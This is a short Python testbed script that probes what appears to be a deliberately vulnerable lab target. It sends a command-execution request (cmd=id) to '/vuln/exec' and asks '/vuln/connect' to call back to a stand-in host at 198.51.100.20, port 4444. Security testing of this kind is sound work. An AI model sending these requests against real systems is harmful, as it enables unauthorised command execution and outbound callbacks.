"""Testbed scenario declared-endpoint: the target calls back to an endpoint the user declared for the run."""

import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1]


def get(endpoint, **params):
    """GET on the target; returns the body, or None (and says why) on any failure."""
    url = BASE + endpoint + ("?" + urllib.parse.urlencode(params) if params else "")
    try:
        with urllib.request.urlopen(url, timeout=10) as resp:
            return resp.read().decode(errors="replace")
    except OSError as exc:  # URLError and HTTPError are OSErrors
        print(f"[-] {endpoint}: {exc}")
        return None

print(get("/vuln/exec", cmd="id"))
print(get("/vuln/connect", host="198.51.100.20", port="4444", data="callback"))
